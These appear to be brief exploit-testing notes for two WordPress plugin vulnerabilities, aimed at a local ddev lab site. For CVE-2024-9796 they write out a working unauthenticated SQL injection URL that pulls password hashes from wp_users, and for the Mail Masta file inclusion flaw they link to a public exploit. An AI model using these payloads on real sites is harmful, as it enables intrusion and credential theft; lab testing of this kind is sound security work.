- WP-Advanced-Search 
	- CVE-2024-9796
		- [ ] WP-Advanced-Search < 3.3.9.2 - Unauthenticated SQL Injection
		- [ ] `curl "https://wordpress.ddev.site/wp-content/plugins/wp-advanced-search/class.inc/autocompletion/autocompletion-PHP5.5.php?q=admin&t=wp_users%20--&f=user_login&type=&e"`
		- [ ] `https://wordpress.ddev.site/wp-content/plugins/wp-advanced-search/class.inc/autocompletion/autocompletion-PHP5.5.php?q=admin&t=wp_users%20UNION%20SELECT%20user_pass%20FROM%20wp_users--&f=user_login&type=&e`
- Mail Masta
	 - CVE-2016-10956
		- [ ] The mail-masta plugin 1.0 for WordPress has local file inclusion in count_of_send.php and csvexport.php
		- [ ] `https://github.com/p0dalirius/CVE-2016-10956-mail-masta`

